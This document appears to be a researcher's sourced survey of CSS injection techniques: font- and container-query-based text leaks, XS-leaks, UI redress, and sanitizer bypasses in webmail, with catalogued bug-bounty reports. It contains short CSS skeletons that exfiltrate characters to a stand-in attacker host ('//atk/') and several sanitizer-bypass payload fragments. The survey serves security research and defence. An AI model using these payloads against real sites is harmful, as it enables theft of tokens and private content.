# A2: CSS injection beyond attribute selectors (text leaks, side channels, UI redress, sanitizer bypass, legacy, new primitives, CTF labs)

Research date: 2026-11-08. All content is paraphrased from primary sources; URLs sit next to each claim.
Browser version numbers come from MDN browser-compat-data (BCD) v8.1.8 (2026-11-02), pulled from
`https://cdn.jsdelivr.net/npm/@mdn/browser-compat-data/data.json`. Releases current on that date were Chrome 156, Firefox 159 and Safari 27.2.
Anything I could not confirm against a primary source is marked **UNVERIFIED**.
No traffic was sent to any bug bounty target. The H1 reports were read from the local corpus
`~/recon/_playbook/corpus/disclosures/bodies/rep_<id>.json`, which has no network cost.

---

## A. Leaking TEXT NODES (not attributes)

### A1. @font-face `unicode-range` charset detection
- **Who/when:** Masato Kinugawa, blog post dated **2015-10-24**. Japanese: https://masatokinugawa.l0.cm/2015/10/css-based-attack-abusing-unicode-range.html. English: https://mksben.l0.cm/2015/10/css-based-attack-abusing-unicode-range.html. He reported it to Chromium as crbug 543078, which now lives at https://issues.chromium.org/issues/40083029, and it was closed **WontFix** as spec-conformant behaviour. Pepe Vila's 2019 slides (https://vwzq.net/slides/2019-s3_css_injection_attacks.pdf) give the same attribution.
- **Mechanism:** a browser downloads a webfont only when the text it styles contains a code point inside that face's `unicode-range`. Declare one face per character, all under the same family name and each pointing at a distinct attacker URL. Apply that family to the target element. The set of URLs that get requested is the set of characters present.
- **Preconditions:** you can inject a `<style>` block or a stylesheet, and you can select the target element. CSP must allow `font-src` (or `default-src`) to reach your host.
- **Skeleton:**
  ```css
  @font-face{font-family:p;src:url(//atk/?A);unicode-range:U+0041}
  @font-face{font-family:p;src:url(//atk/?B);unicode-range:U+0042}
  /* ...one per char... */
  #secret{font-family:p}
  ```
- **2026 status:** still works in every engine, since this is how `unicode-range` is specified. BCD support: Chrome 1, Firefox 36, Safari 3.1.
- **Limits:** you get the character **set** only, with no order and no counts, because each font is fetched once. Kinugawa and Vila both note this.
- **Variant without network (font-src blocked):** use `src: local("Comic Sans MS")` or another tall local font. A matching character then changes layout, and a scrollbar or size oracle reports it. See A4.
- **Tooling:** none dedicated. HackTricks shows the PoC at https://github.com/HackTricks-wiki/hacktricks/blob/master/src/pentesting-web/xs-search/css-injection/README.md.

### A2. Font ligatures + scrollbar width oracle (Bentkowski 2017)
- **Who/when:** Michał Bentkowski (Securitum). The Polish original, "Wykradanie danych w świetnym stylu – czyli jak wykorzystać CSS-y do ataków na webaplikację", is dated **2017-09-25**: https://sekurak.pl/wykradanie-danych-w-swietnym-stylu-czyli-jak-wykorzystac-css-y-do-atakow-na-webaplikacje/. The English version, "Stealing Data in Great style – how to use CSS to attack web application", was at https://research.securitum.com/stealing-data-in-great-style-how-to-use-css-to-attack-web-application/. **That URL now 302-redirects to securitum.com/pentest-chronicles.html**, so use the Wayback copy https://web.archive.org/web/20240222174432/https://research.securitum.com/stealing-data-in-great-style-how-to-use-css-to-attack-web-application/. Vila's 2019 slides call this the first public working PoC.
- **Mechanism:**
  1. Build a font in which every glyph has zero advance width, plus one ligature for a specific 2-character sequence that has a huge advance (`horiz-adv-x` about 8000 to 10000).
  2. Render the target text in that font with `white-space:nowrap` inside a narrow box. If the sequence is present, the ligature fires, the content overflows, and a horizontal scrollbar appears.
  3. Style `::-webkit-scrollbar:horizontal` with `background:url(//atk/...)`. The scrollbar is painted only when it exists, so the request only fires when the sequence matched.
  4. Repeat with 3-character ligatures that start with the known prefix, then 4 characters, and so on. Order and repeated characters are recovered because each step extends a known prefix.
  5. Bentkowski used 2 iframes per step and split the alphabet in half each round (0-7 vs 8-f) to binary-search each character. Fonts are preloaded into the memory cache so the scrollbar does not flash.
- **SVG fonts:** the glyphs are authored as an SVG font (`<glyph unicode="XY" horiz-adv-x="8000" d="M1 0z"/>`). Browsers no longer accept SVG fonts in `@font-face`, so they are converted to WOFF with **FontForge** (`fontforge script.fontforge <file>.svg`). The sekurak article says this explicitly.
- **SVG-font removal in Chrome:** BCD `css.at-rules.font-face.SVG_fonts` gives Chrome 1, **removed in 38**, Firefox never, **Safari 3.1, still supported**. Blink-dev "Intent to Deprecate and Remove SVG fonts": https://groups.google.com/a/chromium.org/g/blink-dev/c/pYbbUcYvlYY/m/BSYDa52XesAJ. I did not open that thread. A search snippet says SVG fonts stayed only on Windows XP/Vista after 38; **UNVERIFIED detail**.
- **Kinugawa's 2021 Safari variant:** "Data Exfiltration via CSS + SVG Font", **2021-11-28**, https://mksben.l0.cm/2021/11/css-exfiltration-svg-font.html, repo https://github.com/masatokinugawa/css-exfiltration-svg-font, PoC https://l0.cm/svg_font/poc.php (Safari only). He defines the font **inline as an SVG `<font>` element** rather than fetching it, so `font-src` CSP never applies. It still needs `img-src` to reach the attacker for the scrollbar background. The PoC drives steps with `window.open()` windows. It works only in **Safari**, because Chrome and Firefox do not support SVG fonts.
- **Preconditions:** stylesheet injection. A scrollbar pseudo-element must exist, which means WebKit or Blink: BCD `::-webkit-scrollbar` is Chrome 2 and Safari 4, with only a partial and later removed entry in Firefox (153, removed 155). You also need to iterate, either by reframing or reloading the victim page, or with recursive `@import` (A6). The leaked text must be rendered, so use `script{display:block}` to leak inline scripts.
- **Skeleton:**
  ```css
  @font-face{font-family:hack;src:url(//atk/font/<prefix>.woff)}
  body{white-space:nowrap;font-family:hack}
  body::-webkit-scrollbar{background:blue}
  body::-webkit-scrollbar:horizontal{background:url(//atk/hit/<prefix>)}
  ```
- **2026 status:** works in Chromium and Safari. The scrollbar oracle is the only browser-specific part, and fontleak (A3) replaced it with container queries, which work everywhere.
- **Tooling:** Bentkowski's FontForge scripts are inside the article. Pepe Vila's recursive re-implementation is https://github.com/cgvwzq/css-scrollbar-attack (video https://www.youtube.com/watch?v=aQ6V2pdfgmg).

### A3. 2024–2026 text-node exfil research

**(a) fontleak**: Dragos Albastroiu (handle "adragos"), **2025-04-16**. Note: it is **not by Jorian Woltjer**. Jorian's book only links to it. Sources: https://adragos.ro/fontleak/, repo https://github.com/adrgs/fontleak (MIT, Docker `ghcr.io/adrgs/fontleak:latest`), announcement https://x.com/adragos_/status/1912601296181555521. It was nominated for PortSwigger's Top 10 of 2025 (https://portswigger.net/research/top-10-web-hacking-techniques-of-2025-nominations-open).
- **Mechanism:** a generated font uses OpenType GSUB contextual substitutions so that, at index *i*, the character found there becomes a glyph whose **width encodes the character** (for example 1–10px for 0–9 and 11px for "unknown"). A **container query** on a sibling or parent then reads that width (container width = parent width minus the glyph width), and each `@container (width: N)` branch loads a distinct `url()`. That is how a width becomes a request **without any scrollbar**.
- **Iteration, by browser:**
  - Chrome: **import chaining**. The server holds the next `@import` open until the previous leak arrives.
  - Safari: **font chaining**. Fonts are generated dynamically to replace the known prefix with marker glyphs and are loaded in sequence through animations.
  - Static mode (`/static` endpoint): CSS animations cycle through indices with no remote stylesheet. It is slower, but works when `@import` is blocked and only `img-src`/`font-src` are relaxed.
- **Browsers:** latest Chrome, Firefox and Safari. The Safari asterisk covers ligature application across pseudo-elements.
- **Speed (author's numbers):** 2,400 characters from chatgpt.com in about 7 minutes. In optimised cases, "1k characters in under a minute".
- **Limits:** Latin alphabet only, as stated. It needs fonts from an allowed source and some request channel. It leaks inline `<script>` text. The author notes DOMPurify allows `<style>` by default, which is why DOMPurify-sanitised HTML injection is in scope.
- **Repo params:** `selector` (default `script:first-of-type`), `parent`, `alphabet`, `timeout`, `length` (default 100), `prefix`.

**(b) "Bench Press: Leaking Text Nodes with CSS"**: Paul Gerste (pspaul), **2024-10-20**, https://blog.pspaul.de/posts/bench-press-leaking-text-nodes-with-css/. This is the Hack.lu CTF 2024 challenge "Bench Press".
- **Constraints solved:** CSP `default-src 'none'; style-src 'unsafe-inline'; img-src http: https:; sandbox allow-forms`. That means **no remote fonts, no @import, and no JS**. The target is a 30-hex-char token inside `<script>`.
- **Mechanism (fontless, single stylesheet):**
  1. Force one character per line with a monospace font, a narrow width and `word-break`.
  2. Give each candidate character a **unique height** with per-character `@font-face{src:local('DejaVu Sans Mono');unicode-range:U+XX;descent-override:NNN%}`.
  3. **Measure element height in pure CSS** with a scroll-driven animation (`view-timeline` + `animation-timeline` + `@property` typed numbers). The trick comes from Temani Afif on frontendmasters.com.
  4. Animate `::first-line` font-size downward so that one more character joins the fixed-height first line on each step, then compute the height delta from the previous step.
  5. Cache the previous value with an animation toggled through `@container style(--do-save:'y')`. This is needed because animations cannot change animation properties.
  6. Turn the number into a URL with a **paused animation whose negative `animation-delay` selects a keyframe**, each keyframe setting `--img-bits:'//atk/X'`, then `background-image:image-set(var(--img-bits) 1x)`.
- **This solves the duplicate-character problem** that defeats unicode-range.
- **Browser:** Chrome only when published. Author's table: `timeline-scope` Chrome 116+, `view-timeline`/`animation-timeline`/`animation-range` 115+, `descent-override` Chrome 87/Firefox 89, `@container style()` Chrome 111/Safari 18. BCD now records Firefox 159 and Safari 26 for `animation-timeline`/`timeline-scope`, and `@container style()` for custom properties in Firefox 151. **Cross-browser behaviour in 2026 not tested: UNVERIFIED.**
- **Limits:** floating-point precision breaks long leaks. It must be calibrated to a local font installed on the victim. About 500ms per character is a safe speed.
- **Repo:** the author promised one ("in the coming days"); I did not find it. **UNVERIFIED.**

**(c) "Styled to Steal: The Overlooked Attack Surface in Email Clients"**: Leon Trampert, Daniel Weber, Christian Rossow, Michael Schwarz (CISPA), **ACM CCS 2025** (Oct 13–17, 2025), DOI https://doi.org/10.1145/3719027.3765189, PDF https://misc0110.net/files/stylemail_ccs25.pdf, artifact https://github.com/cispa/stylemail (Zenodo 10.5281/zenodo.17019769).
- **Mechanism:** three standard features. **Container queries** measure width, **lazy-loaded web fonts** are generated server-side from the prefix leaked so far, and **contextual ligatures** give each next character a unique width. CSS animations swap fonts so the whole plaintext leaks in **one rendering pass**, with no user interaction and no visual artifacts.
- **Results:** PGP-decrypted plaintext stolen in **Thunderbird and KMail**, at about **2 B/s** for arbitrary text and instantly for known formats such as card numbers.
- **Disclosure:** Mozilla said a Thunderbird fix would ship in the next stable release, KDE planned a fix, GPGTools said it was not exploitable, and Meta extended its Code Verify extension to cover CSS. DOMPurify and Firefox's HTML Sanitizer maintainers acknowledged the gap but **will not change their defaults**, because `<style>` stays allowed.
- **Browsers:** they claim it works across Chromium, Firefox and Safari engines.

**(d) PortSwigger 2025–2026 (attribute- and number-focused, but relevant):**
- Gareth Heyes, "Inline Style Exfiltration", **2025-08-26**, https://portswigger.net/research/inline-style-exfiltration. Uses `attr()` + `if(style(--val:"x"):url(..);else:..)` + `image-set()` **inside a single `style=` attribute**, with no selectors and no stylesheet. Chromium only. Suited to enumerable values such as IDs or usernames. Burp custom action: https://github.com/PortSwigger/bambdas/blob/main/CustomAction/InlineStyleAttributeStealer.bambda. The comparison needs **double quotes**.
- Alex Craig, "Smashing the token limit with overlapping fragments", **2026-10-05** (updated 10-28), https://portswigger.net/research/smashing-the-token-limit. Puts `[attr*="xyz"]` probes for every n-gram in **one stylesheet**, with no @import, then stitches the reported fragments as a de Bruijn-style graph on the server. Example: a 12-hex token with 99% single-guess accuracy from a 1.33 MB sheet.
- Gareth Heyes, "CSS: the bomb inside your inbox" (2026-08-06, details in section D) includes a **numeric text-node leak that works under a CSP blocking all external requests**:
  1. Per-digit `@font-face{src:local('Courier New');unicode-range:U+003X;descent-override:...}` changes height per digit.
  2. An animation iterates the digits and the font metrics give digit counts.
  3. `inset:max(var(--zero1,100%),...)` makes only the link encoding the right digit composition cover the screen.
  4. The victim's **next click** exfiltrates through that link's URL hash.

### A4. Fontless charset leak: animation + `::first-line` + local tall font + scrollbar (2019)
- **Who/when:** Pepe Vila (@cgvwzq) and @terjanq. PoC https://demo.vwzq.net/css2.html, from the Slackers thread "What can we do with single CSS injection?" https://www.reddit.com/r/Slackers/comments/dzrx2s/what_can_we_do_with_single_css_injection/. Date about late 2019, inferred from the reddit id; **exact date UNVERIFIED**.
- **Mechanism:**
  1. Animate the container `width` (or `::first-line` font-size) so characters move one at a time from the second line into the first.
  2. Make `::first-line` visible at a normal size and the rest of the text `font-size:0`.
  3. Cycle a `font-family` animation through faces like `@font-face{font-family:has_A;src:local("Comic Sans MS");unicode-range:U+41}`. When the newly exposed character matches, the tall local font makes the line taller, a vertical scrollbar appears, and `::-webkit-scrollbar:vertical{background:url(...)}` fires.
- **Needs:** WebKit or Blink scrollbar styling, and img-src to the attacker. It does not need font-src.
- **Limits:** a repeat is only detected as "repeat happened", not which character. Gerste's A3(b) fixes this with height arithmetic.
- **Other fontless variants:** Huli's justCTF 2022 writeup (https://blog.huli.tw/2022/06/14/en/justctf-2022-writeup/#ninja1-solves) describes attempts that **did not work in that challenge**: hiding a button for a bot to click, same-origin cache timing, and timing hundreds of local font loads. Treat them as ideas only.
- **@container queries:** these are now the general-purpose measurement oracle (fontleak, Styled to Steal, Bench Press). BCD for `@container`: Chrome 105, Firefox 110, Safari 16. That is why 2025+ techniques no longer need `::-webkit-scrollbar`.
- **`::first-letter`:** appears in a **Chromium crash used as an XS-leak oracle**, `@starting-style{input[value^="S"]::first-letter{color:red}}` (issues.chromium.org/435225409, cited by Jorian Woltjer https://book.jorianwoltjer.com/web/client-side/css-injection). I found no text-leak technique that relies on `::first-letter`. Crash fix status is **UNVERIFIED**.

### A5. Scroll-to-Text-Fragment (STTF) + CSS
- **Who/when:** SECFORCE blog, "New technique of stealing data using CSS and Scroll-to-Text Fragment feature", https://www.secforce.com/blog/new-technique-of-stealing-data-using-css-and-scroll-to-text-fragment-feature/. The page metadata only says "SECFORCE". The CCS'25 paper cites it as **Maciej Piechota, 2022**, so author and date come from that citation; **the page itself is not confirmed**. CTF exploit gist by haqpl: https://gist.github.com/haqpl/52455c8ddfec33aeefb468301d70b6eb.
- **Mechanism:** inject `:target::before{content:url(//atk/?hit)}` and send the victim to `victim/?inject=...#:~:text=WORD`. If WORD exists, the browser makes the containing element the target, `:target` matches, and the pseudo-element image loads. That gives **one bit per navigation**: does this word or phrase exist?
- **Preconditions:** HTML or CSS injection on the page, and a **top-level** navigation, because STTF is disabled in iframes. Chromium bug 1214792 was a temporary iframe bypass. It also requires **user activation**. The author's bypasses were a social-engineering repeated Enter press, where activation carried across redirects, and a uBlock Origin auto-click.
- **Limits:** only whole words or phrases, with no regex or prefix matching, so it cannot leak tokens.
- **2026 status:** BCD `::target-text` is Chrome 89, Firefox 131, Safari 18.2, so text fragments are now cross-engine. Whether `:target` fires on an STTF match in Firefox and Safari the same way it does in Chrome is **UNVERIFIED**.

### A6. Supporting primitive: recursive `@import` iteration
- Pepe Vila's PoC gist https://gist.github.com/cgvwzq/6260f0f0a47c009c87b4d46ce3808231 (2019 slides). `style_N.css` leaks a step and then `@import`s `style_N+1.css`, which the server only answers once the leak arrives. d0nut later published it as the `sic` tool (https://github.com/d0nutptr/sic) and the "Better Exfiltration via HTML Injection" post (https://d0nut.medium.com/better-exfiltration-via-html-injection-31c72a2dae8b).
- **Firefox caveat:** Bentkowski, 2020-02-21, https://sekurak.pl/eksfiltracja-danych-w-firefoksie-za-pomoca-css-ow-i-jednego-punktu-wstrzykniecia/. Firefox applies `@import` synchronously, so the chain stalls. He worked around it with separate `<style>` blocks, **HTTP/2** multiplexing and multiple hostnames to escape the 6-connection limit, and leaked a token in under 3 seconds. Code: https://github.com/securitum/research/tree/master/r2020_firefox-css-data-exfil. The article ties it to **CVE-2019-17016**.
- **Webmail caveat:** Heyes 2026 found Firefox blocked `@import` and animations in the paste-race context he tested (Yahoo/AOL), which forced him to use attribute-only brute force.

---
## B. CSS in XS-leaks and side channels

Note on scope: most of these need **JavaScript on the attacker's page** (timing, frame counting, onload). On the victim page itself, a CSS injection only provides the *condition*, for example making a selector match change something observable. Cross-site leaks therefore pair "CSS on victim" with "JS on attacker page".

### B1. `:visited` history sniffing
- **2010 fix:** David Baron (Mozilla), "Preventing attacks on a user's history through CSS :visited selectors", https://dbaron.org/mozilla/visited-privacy. Mozilla Security Blog "Plugging the CSS History Leak" was dated 2010-03-31 (per search results; the blog post itself was not opened, **UNVERIFIED** beyond the snippet). The fix restricts `:visited` to colour properties and makes `getComputedStyle` report unvisited. All major engines adopted it (WebKit changeset https://trac.webkit.org/changeset/57292/webkit).
- **2013 redraw timing:** Paul Stone, "Pixel Perfect Timing Attacks with HTML5", Context Information Security, Black Hat USA 2013 (whitepaper dated July 2013), https://gwern.net/doc/cs/js/2013-stone.pdf.
  - (1) **Link repaint timing:** `requestAnimationFrame` measures whether changing a link's href triggers a repaint, which reveals visited state. Tested on Chrome 27, Firefox 21 and IE10. The IE test ran about 58 URLs/s; the theoretical limit in Chrome was about 30 URLs/s per frame pair.
  - (2) **SVG filter timing** (feMorphology) reads cross-origin iframe pixels and link colours, OCR-style.
  - Reported to Mozilla in Dec 2011 (SVG filter) and to vendors in June 2013. Firefox 22 removed the feMorphology timing difference (bugs: Mozilla 711043, MFSA 2013-55; Chromium 251711; repaint: Mozilla 884270, Chromium 252165).
- **2018:** Smith, Disselkoen, Narayan, Brown, Stefan, "Browser history re:visited", USENIX WOOT 2018, https://cseweb.ucsd.edu/~dstefan/pubs/smith:2018:browser.pdf. Four attacks: CSS Paint API, CSS 3D transforms, SVG fill-colouring, and the JS bytecode cache. The CSS Paint API attack reached **3,000 URLs/s**, became **CVE-2018-6137** and earned a $2,000 Chrome bounty.
- **2017/2018 mix-blend-mode pixel stealing:** Ruslan Habalov and Dario Weißer (independently also Max May). A stack of 1×1 divs with blend modes is laid over a cross-origin iframe, and the render time reveals pixel colour. The demo leaked Facebook name, avatar and like status. Fixed in Chrome 63 and Firefox 60; Safari was not affected. Source used: BleepingComputer, 2018-05-31, https://www.bleepingcomputer.com/news/security/css-is-so-overpowered-it-can-deanonymize-facebook-users/. The primary write-up https://www.evonide.com/side-channel-attacking-browsers-through-css3-features/ refused connection from here, so treat this as **secondary-sourced**. The CVE is stated as CVE-2017-15417 by search snippets only (**UNVERIFIED**).
- **2025 partitioning (the modern answer):** Chrome **136** partitions visited-link history by a triple key of **(link URL, top-level site, frame origin)**, with a "self-links" exception. Kyra Seevers, 2025-04-02, https://developer.chrome.com/blog/visited-links. Intent to ship: https://groups.google.com/a/chromium.org/g/blink-dev/c/8dZqt8JuLdc. Chrome calls itself the first major browser to do this. **Firefox and Safari status: UNVERIFIED.** Firefox has a pref, `layout.css.visited_links_enabled` (per https://xsleaks.dev/docs/attacks/css-tricks/).
- A Chromium issue titled ":visited history leak via CSS transition initiation check on InternalVisitedColor" exists (https://issues.chromium.org/issues/562230438). The tracker needs JS, so I could not read it: **details UNVERIFIED**.
- **For bug bounty:** `:visited` sniffing is browser-vendor scope (Chrome VRP or Mozilla), not app scope.

### B2. XS-Leaks wiki entries that involve CSS
- **CSS Tricks** (https://xsleaks.dev/docs/attacks/css-tricks/, last updated 2025-05-09):
  - history via `:visited` with mix-blend-mode or render timing
  - status-code leak through history (Chromium only stores 200s in history)
  - "Evil Captcha" (CSS crops a framed page so the user retypes secret characters; XFO stops it)
  - autocomplete abuse
  - custom-cursor social engineering
- **Scroll to Text Fragment** (https://xsleaks.dev/docs/attacks/experiments/scroll-to-text-fragment/, published 2020-10-01, updated 2021-11-05): detect STTF scrolling with IntersectionObserver, or **lazy-loaded images** that only load once scrolled into view (check whether the image got cached). Chrome limits STTF to top-level navigations.
- **Frame counting** (https://xsleaks.dev/docs/attacks/frame-counting/): an injected rule like `html:has(...) #x{display:none}` on an `<object>`/`<iframe>` changes `window.length`, which a cross-origin opener can read. Jorian Woltjer's CSS page documents this.

### B3. Crash and DoS oracles (2024–2025 CTF-era research)
- **Renderer crash as a boolean:** a selector match applies CSS that crashes the renderer. Chrome Full Site Isolation shares the process for same-site frames, so the attacker detects the crash from a missing `onload` or from `history.length`. Sources: Jorian Woltjer, x3CTF "blogdog" write-up https://jorianwoltjer.com/blog/p/ctf/x3ctf-blogdog-new-css-injection-xs-leak (crash from `linear-gradient(in display-p3, ...)`), and Huli's DiceCTF 2024 write-up https://blog.huli.tw/2024/02/12/en/dicectf-2024-writeup/ (another-csp, `color-mix` + relative colour crash).
- **Exponential custom-property expansion** (nested `var()` lists of `url()`s) makes a slow page that serves as a timing oracle. Same DiceCTF write-up.
- **Status:** these are individual Chromium bugs that get patched (for example Jorian lists issues.chromium.org/435225409 for an `@starting-style` + `::first-letter` crash). **Assume any given crash is fixed** and recheck before use. The technique class remains.
- **Connection-pool exhaustion** (about 256 sockets in Chrome) gives a cross-site counter. See the Jorian Woltjer CSS page and https://xsleaks.dev/.

### B4. `content-visibility`, lazy loading
- `content-visibility` (BCD: Chrome 85, Firefox 125, Safari 18). **I found no published research using it as a leak primitive: UNVERIFIED / open question.**
- **Lazy loading as a CSS-conditional fetch:** `<img loading=lazy>` with `display:none` makes no request until CSS makes it visible. This turns *any* selector match into a network request **even when CSS `url()` is filtered**, because the image URL lives in HTML. Used in Google CTF 2024 "IN-THE-SHADOWS" (Huli, https://blog.huli.tw/2024/06/28/en/google-ctf-2024-writeup/) and in Heyes' 2026 "HTML-only keylogger" idea with `<selectedcontent>`. BCD `img loading`: Chrome 77, Firefox 75, Safari 15.4.

---

## C. UI redress or phishing via CSS injection without script

### C1. Primitives
- **Full-viewport overlay:** `position:fixed; inset:0; z-index:<huge>` on an attacker-controlled element. Many sanitizers specifically block or downgrade `position:fixed` (Roundcube rewrites it to `absolute`), so bypassing that rule is the bug.
- **Click redirection ("CSS hotwiring"):** Gareth Heyes, 2026. A `::before`/`::after` pseudo-element on a **trusted UI control** is stretched to cover the viewport. A pseudo-element belongs to its element for hit-testing, so clicking anywhere activates that control. Stacking several with increasing `z-index` forces multi-step actions. **`content` must be set**, otherwise the pseudo-element is not generated. Source: https://portswigger.net/research/css-the-bomb-inside-your-inbox.
- **`<label for=ID>`** (HTML, not CSS, but it appears in the same reports): a label inside untrusted content activates any labelable control with that id in the trusted UI. Heyes reported this against Outlook as unfixed at publication.
- **`pointer-events:none`** on an overlay lets clicks fall through to the real control underneath while the user sees attacker content. This is the inverse of hotwiring. It is a standard property; I did not find a dedicated research write-up.
- **Text replacement:** hide real text (`font-size:0`, `color:transparent`, `visibility:hidden`) and supply fake text via `::before{content:"..."}`. Heyes 2026 used this "rendering disparity" to show different text to a human than to an AI agent reading the DOM.
- **Hiding warnings:** `display:none` on a banner selector (for example an "external sender" or "unverified" warning). **I found no paid public report that is specifically about hiding a warning: UNVERIFIED.**

### C2. Real, accepted cases (H1, from the local corpus; amounts as recorded)

| Report | Program | Year | What | Outcome |
|---|---|---|---|---|
| https://hackerone.com/reports/3590586 | Nextcloud (Roundcube) | 2026 | Sanitizer turned `position:fixed` into `absolute` only on an exact string match, so `fixed !important` passed through, giving a full-viewport overlay over the preview pane and the whole window | Resolved, Medium 5.4 (reporter-rated), **no bounty** |
| https://hackerone.com/reports/3590583 | Nextcloud (Roundcube) | 2026 | `<body background=...>` copied **unquoted** into `url(...)`, so a `)` breaks out into inline CSS that loads remote resources despite "block remote images" | Resolved, Medium 5.4, no bounty |
| https://hackerone.com/reports/3443563 | Nextcloud (Roundcube) | 2025 | A CSS escape (`\0026` decodes to `&`) built an entity-like sequence that confused the style washer, allowing arbitrary `url()` for an IP/UA leak | Resolved, Medium 4.3, no bounty |
| https://hackerone.com/reports/679969 | Slack | 2019 | A theme colour field injected `} html{display:none}`. The desktop app stopped rendering, and the reporter said it survived reinstall | Resolved, Medium 4.3, bounty paid (amount hidden) |
| https://hackerone.com/reports/587727 | phpBB | 2019 | BBCode tag value became a `style` attribute, allowing `position:fixed` page redressing | Resolved, Medium, no bounty |
| https://hackerone.com/reports/500436 | Grammarly | 2019 | `extcss=` parameter loaded an arbitrary stylesheet, framed as phishing | Resolved, Low, **$250** |
| https://hackerone.com/reports/46072 | HackerOne | 2015 | danlec: backslash-escaped `<http://...>` autolinks rendered raw HTML, including `<style>`. Showed a full-cover link for phishing and a redirect-warning bypass | Resolved, High, **$5,000** |
| https://hackerone.com/reports/386334 | Chaturbate | 2018 | nahamsec: `bgcolor=}*{...` CSS injection used with d0nut's live attribute-selector token stealer for CSRF token theft | Resolved, High, bounty paid (amount hidden) |
| https://hackerone.com/reports/1245165 | Acronis | 2021 | Client-side path traversal into the theme CSS URL, plus an open redirect, loaded attacker CSS used for data exfil | Resolved, Medium, bounty paid |
| https://hackerone.com/reports/758002 | Phabricator | 2019 | Markdown link attribute injection used for a fixed overlay deface and tab-nabbing | Resolved |

Fastmail paid Heyes **$1,000 each for two CSS mutation bugs** (section D).

### C3. How researchers made UI-only impact convincing (patterns that got accepted)
1. **Break the product's own promise.** "Remote images blocked" and "message can't escape its pane" are documented guarantees, so a bypass is a bug even without a data leak (Roundcube 3590583/3443563, Heyes on ProtonMail's tracker-protection docs).
2. **Show the escape from the trust boundary.** Use screenshots in both the iframe preview *and* the full-window view (3590586), so it is clearly not just "styling my own message".
3. **Attach the overlay to a credential-relevant story without collecting anything:** a "session expired" link to an external page (3590586), or a whole-submission link (46072).
4. **Show persistence or reach.** The Slack theme survived reinstall and themes are shareable (679969).
5. **Chain to data:** a CSRF token via attribute selectors (386334), or click hijacking of a privileged action (Heyes hotwiring).
6. **Name the sanitizer and the exact rule bypassed** (string-equality check, unquoted sink, escape decoding), so the fix is obvious and triage is quick.
Low or no bounty is common for pure UI redress (Nextcloud/Roundcube: no bounty; Grammarly: $250). Payouts rise when the chain reaches a token or a privileged action.

---

## D. Sanitizer and filter bypass with CSS syntax

### D1. Spec facts behind most bypasses (CSS Syntax Level 3, https://www.w3.org/TR/css-syntax-3/)
- **Preprocessing:** CR, FF and CRLF become LF. **U+0000 and surrogates become U+FFFD** (§3.3).
- **Hex escapes:** `\` + 1–6 hex digits, optionally followed by **one** whitespace that is swallowed. A value of zero, a surrogate or an out-of-range value becomes U+FFFD (§4.3.7). So `\75 rl(` and `\000075rl(` both spell `url(`.
- **Escapes count inside identifiers**, and an ident-like token that equals `url` case-insensitively and is followed by `(` becomes a **url-token** (§4.3.4). Therefore `u\72l(`, `\75 rl(` and `URL(` are all real `url()`. This is exactly the Chaturbate Camo-proxy bypass, https://hackerone.com/reports/745953 (2019, Low, bounty flagged): the rewriter looked for the literal `url(`.
- **Comments are recognized only between tokens** (§4.3.2). `u/**/rl(` is **not** `url(` in modern CSS; this was an old IE `expression()` trick only (OWASP cheat sheet, section E). Inside an **unquoted** `url(...)`, `/*` is **not** a comment. Heyes 2026 shows `url(/*Not a Comment*/)` vs `url('x'/*Is a Comment*/)`, and sanitizers that strip comments naively get this wrong.
- **Strings:** an escaped newline is a line continuation and an unescaped newline produces a bad-string (§4.3.5).
- **`!important`:** the grammar allows whitespace between `!` and `important` (railroad diagram). Sanitizers that compare whole values (`=== 'fixed'`) miss `fixed !important` (Nextcloud 3590586).

### D2. Webmail research catalogue: Gareth Heyes, "CSS: the bomb inside your inbox"
PortSwigger, published **2026-08-06** (updated 08-13), Black Hat USA 2026. https://portswigger.net/research/css-the-bomb-inside-your-inbox. Materials: https://github.com/portswigger/css-the-bomb-inside-your-inbox.
- **Request sinks he enumerated:** `url()`, `image-set()` and `-webkit-image-set()` (quoted strings work without `url()`), every `@import` form (`@import "/x";`, `@import /x ;`), and **`/*# sourceMappingURL=... */`** (a devtools-time request).
- **Syntax quirks:**
  - missing closing parens are tolerated
  - `0%url(...)` and `calc(...)url(...)` work with no separator
  - `--&#0` (NUL) custom-property names
  - **Firefox ignores `}` before a property name** (`style="}color:red"`), which defeats property deny-lists
  - **escapes between slashes**, `url(/\0a/evil)` and `url(/\D/evil)`, look relative to a sanitizer but resolve as a protocol-relative host in the browser
- **Image-proxy bypasses:**
  - **Fastmail:** `content:url(/\5c/user.fm/...)`. The sanitizer saw a relative path; the browser loaded an allow-listed `user.fm` host whose access log the attacker can read.
  - **ProtonMail:** comment-nesting confused the `Url(` rewriter. Proton first rejected it, then fixed it silently.
  - **Gmail:** `image-set(var(--x,'//host'))`. The sanitizer emptied literal strings but not a **custom-property fallback**. Reported as still unpatched.
- **Fastmail CSSOM mutation bugs (the two paid ones, $1,000 each).** Fastmail parses the email's CSS through the browser's **CSSOM**, prefixes selectors (for example `.x` becomes `.defanged5-x`) so rules only affect the message, then **re-serializes** the rules. Chrome's serializer **decodes escapes** in some fields.
  1. **`@keyframes` name:** `@keyframes foo\7d\2a {...}` reads back as `@keyframes foo } * {...`. A name built entirely from escapes (`\7b\7d\7d\2a\7b...`) serializes to `@keyframes {}}*{color:red} {...}`. The re-emitted text now contains a top-level `*{...}` rule with no prefix, which styles the whole Fastmail UI.
  2. **`@media` query:** escapes inside a media query (`@media s\63\72...\7d\2a\7b... print{...}`) come back through `rule.media.mediaText` as `screen } * {color:red} print{...}`, and Fastmail wrote `mediaText` into the output unfiltered. The fix: skip any media text that matches `/[^A-Za-z0-9:,.()_\-\/]/`.
  - **Lesson:** sanitizing CSS through CSSOM read-back is a **mutation** surface (analogous to mXSS). Allow-list characters in any name or keyword you re-emit. Heyes says these mutations "still exist in Chrome today".
- **Outlook "CSS gadget":** Outlook (DOMPurify-based) allowed `data-*` attributes, and a first-party library appended nodes with `position:fixed`, a value outside the CSS allow-list. Heyes defines a **CSS gadget** as trusted JS that turns allowed markup into disallowed styles. Allowed properties with `!important` overrode the library's guards. This is the same idea as GitLab report 1409788 (joaxcar 2021, data-attribute gadgets in purified HTML leading to arbitrary POST, High 7.7).
- **Outlook sanitizer bypass:** a malformed `@media` prelude (custom-media-like ident, terminated early) let the following rules pass the sanitizer unprefixed, and an `@import` placed after it got through to CSP. The detailed input/output trail is in the paper. **The final exploit chain is not reproduced here by design; read it at the source.**
